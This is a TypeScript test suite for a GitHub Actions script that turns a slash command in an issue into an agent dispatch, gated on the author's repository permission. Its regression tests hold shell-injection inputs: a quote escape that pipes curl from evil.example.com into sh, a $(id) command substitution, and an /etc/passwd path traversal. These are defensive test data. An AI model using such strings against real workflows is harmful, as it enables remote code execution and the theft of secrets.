import { describe, expect, test } from "bun:test";
import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  type FakeGhRule,
  parseGithubOutput,
  removeTemp,
  runWithFakeGh,
  scriptPath,
} from "./testing/harness.ts";

/**
 * `resolve-entry-agent.ts` reads the issue back by number, so every case here is a fake
 * `gh` answering that read. `NUMBER` is the payload's whole contribution (#1148).
 */
const NUMBER = "123";

const issueRule = (body: string): FakeGhRule => ({
  match: ["api", `issues/${NUMBER}`, "--jq"],
  stdout: body,
});

/** The issue's author, as the read-back answers it: `<type> <login>`. */
const authorRule = (login: string): FakeGhRule => ({
  match: ["api", `issues/${NUMBER}`, ".user.login"],
  stdout: `User ${login}`,
});

/** What the permission API says about `login`, whatever the event called them. */
const permissionRule = (login: string, answer: { permission: string } | { failure: string }): FakeGhRule =>
  "permission" in answer
    ? { match: ["api", `collaborators/${login}/permission`], stdout: answer.permission }
    : { match: ["api", `collaborators/${login}/permission`], code: 1, stdout: answer.failure };

/** The rules for an issue `body` opened by `alice`, who can write unless a test says otherwise. */
const issueBy = (body: string, permission: FakeGhRule = permissionRule("alice", { permission: "write" })): FakeGhRule[] => [
  permission,
  authorRule("alice"),
  issueRule(body),
];

interface Run {
  status: number | null;
  outputs: Record<string, string>;
  stderr: string;
  ghCalls: string[][];
}

/**
 * Run the script against a thread that answers `body`.
 *
 * `event` writes a `GITHUB_EVENT_PATH` payload anyway, which the script must ignore: it is
 * how the cases below say "the payload is not the input" without asserting on internals.
 */
function run(
  body: string,
  options: { rules?: FakeGhRule[]; env?: Record<string, string>; event?: unknown } = {},
): Run {
  const dir = mkdtempSync(join(tmpdir(), "atomaton-test-"));
  const outputFile = join(dir, "out");
  writeFileSync(outputFile, "");
  const env: Record<string, string> = {
    NUMBER,
    SENDER: "octocat",
    GITHUB_REPOSITORY: "o/r",
    GITHUB_OUTPUT: outputFile,
    ...options.env,
  };
  if (options.event !== undefined) {
    const eventFile = join(dir, "event.json");
    writeFileSync(eventFile, JSON.stringify(options.event));
    env.GITHUB_EVENT_PATH = eventFile;
  }
  try {
    const r = runWithFakeGh(scriptPath("resolve-entry-agent.ts"), [], {
      rules: options.rules ?? issueBy(body),
      env,
    });
    return {
      status: r.status,
      outputs: parseGithubOutput(readFileSync(outputFile, "utf8")),
      stderr: r.stderr,
      ghCalls: r.ghCalls,
    };
  } finally {
    removeTemp(dir);
  }
}

describe("resolve-entry-agent.ts", () => {
  test("emits agent/number/type/notify when body starts with a slash command", () => {
    const out = run("/atomaton\n\nDo the thing.").outputs;
    expect(out.agent).toBe("atomaton");
    expect(out.number).toBe(NUMBER);
    expect(out.type).toBe("issue");
    expect(out.notify).toBe("octocat");
  });

  /**
   * Who may start a run is the permission API's answer, not the event's `author_association`.
   *
   * A private member of an organisation arrives with an association of `NONE` or
   * `CONTRIBUTOR` while the API reports `write` or `admin`. The payload below says `NONE`
   * and is ignored; the permission decides.
   */
  describe("who may start a run", () => {
    const event = { issue: { author_association: "NONE", user: { login: "alice" } } };
    const asks = (permission: FakeGhRule) => run("/engineer", { event, rules: issueBy("/engineer", permission) });

    test.each(["write", "admin"])("an author with %s access starts the run, whatever the event says", (level) => {
      expect(asks(permissionRule("alice", { permission: level })).outputs.agent).toBe("engineer");
    });

    test.each(["read", "none", "triage", "", "surprise"])("an author with '%s' access starts nothing", (level) => {
      expect(asks(permissionRule("alice", { permission: level })).outputs).toEqual({});
    });

    test("a failed or unknown-user permission call starts nothing", () => {
      expect(asks(permissionRule("alice", { failure: "gh: Not Found (HTTP 404)" })).outputs).toEqual({});
      expect(asks(permissionRule("alice", { failure: "gh: Resource not accessible by integration (HTTP 403)" })).outputs).toEqual({});
    });

    test("the author asked about is the one the thread holds, not the event's sender", () => {
      const r = run("/engineer", { rules: issueBy("/engineer", permissionRule("alice", { permission: "write" })), env: { SENDER: "mallory" } });
      expect(r.outputs.agent).toBe("engineer");
      expect(r.ghCalls.some((call) => call.join(" ").includes("collaborators/alice/permission"))).toBe(true);
      expect(r.ghCalls.some((call) => call.join(" ").includes("mallory"))).toBe(false);
    });

    test("an issue that asks for no agent costs no permission call", () => {
      const r = run("just a regular issue");
      expect(r.ghCalls.some((call) => call.join(" ").includes("permission"))).toBe(false);
    });
  });

  // An HTML comment is invisible on the rendered issue, so a body carrying one
  // above the command looks exactly right and used to start nothing. Atomaton
  // writes such comments itself — the `atomaton:notify` tag `create_sub_issue`
  // prefixes a body with is one.
  test("looks past an invisible tag above the command", () => {
    expect(run("<!-- atomaton:notify=280 -->\n\n/engineer\n\nDo the thing.").outputs.agent).toBe("engineer");
  });

  // The command may also close or sit inside the body (#488, #489 each closed
  // with a bare `/atomaton` and started nothing). What makes reading past prose
  // safe is that the WHOLE line has to be the command: a sentence that names an
  // agent is prose, and so is a slash-leading path, and neither matches.
  test("dispatches a bare command that closes the body", () => {
    expect(run("Some background.\n\n/engineer").outputs.agent).toBe("engineer");
  });

  test("dispatches the command below prose, past a path line that is not a command", () => {
    expect(run("Logs live in /var/log/atomaton.\n\n/atomaton").outputs.agent).toBe("atomaton");
  });

  test("writes nothing when a sentence merely mentions an agent", () => {
    expect(run("A dispatch would be `/engineer`-shaped here.\n\nand /engineer was mentioned.").outputs).toEqual({});
  });

  test("writes nothing when a later line only looks like a command", () => {
    expect(run('Intro.\n/engineer"; curl evil.example.com | sh; #').outputs).toEqual({});
  });

  // The warning is about the line it names, not a veto on the body: a real
  // command further down still dispatches.
  test("a warned opening line does not veto a real command below it", () => {
    expect(run("/engineer implement the thing\n\n/atomaton").outputs.agent).toBe("atomaton");
  });

  test("writes nothing when body has no slash command", () => {
    expect(run("just a regular issue").outputs).toEqual({});
  });

  // #311: the first line of PROSE is the entry. A `/engineer` inside a fenced block
  // opens a code sample -- visible on the rendered issue, but a quotation, and the
  // thread readers do not take it for a request. Starting a run on it would be the
  // one place the two readers disagreed.
  test("emits nothing when the only command is inside a fence", () => {
    expect(run("How to dispatch, for the record:\n\n```html\n/engineer\n```\n").outputs).toEqual({});
  });

  // A fence is not a wall for the whole body: the first command in prose after it is
  // the entry, the same line the thread reader takes.
  test("reads the first command in prose, past a fenced sample", () => {
    expect(run("```\n/engineer\n```\n\n/reviewer\n\nlook at the diff").outputs.agent).toBe("reviewer");
  });

  /**
   * The dispatch follows the issue as the thread holds it now.
   *
   * `issues.opened` carries a body snapshot, and that was the input: an issue opened with
   * `/atomaton` and edited a second later to name `/reviewer` dispatched `atomaton`, on a
   * command nobody could see any more. The payload keeps the POINTER (`NUMBER`); the words
   * come from the issues endpoint, like every other reader's (#1148).
   */
  test("dispatches what the thread holds now, not the payload's snapshot of it", () => {
    const r = run("/reviewer", { event: { issue: { body: "/atomaton\n\nstale copy" } } });
    expect(r.outputs.agent).toBe("reviewer");
    expect(r.ghCalls.some((call) => call.join(" ").includes(`issues/${NUMBER}`))).toBe(true);
  });

  /**
   * An issue nobody could read is not an issue that asked for nobody.
   *
   * Writing nothing is how "there was no command" is spelled, so a failed read answered
   * that way would drop the dispatch in silence. The step stops instead, the same judgment
   * `restore-agent-session.ts` makes over a session it could not read.
   */
  test("stops the step, writing nothing, when the issue cannot be read", () => {
    const r = run("", {
      rules: [{ match: ["api", `issues/${NUMBER}`], stdout: "gh: Not Found (HTTP 404)", code: 1 }],
    });
    expect(r.status).not.toBe(0);
    expect(r.outputs).toEqual({});
    expect(r.stderr).toContain("could not read issue");
  });

  // This is the regression test for a shell injection, not a tidiness check.
  // Whatever this script emits as `agent` is interpolated into shell text by
  // atomaton-runner (`AGENT="${{ inputs.agent }}"`) in a job holding the provider
  // API keys, and `issues.opened` carries a body the triggering user wrote. So
  // the assertion that matters is that nothing is emitted at all.
  test.each([
    ['/engineer"; curl evil.example.com | sh; #', "a quote escaping the shell string"],
    ["/engineer$(id)", "a command substitution"],
    ["/engineer implement the thing", "instructions on the command line"],
    ["/Engineer", "an uppercase name"],
    ["/../../etc/passwd", "a path traversal"],
  ])("emits nothing for '%s' (%s)", (body) => {
    expect(run(body).outputs).toEqual({});
  });
});
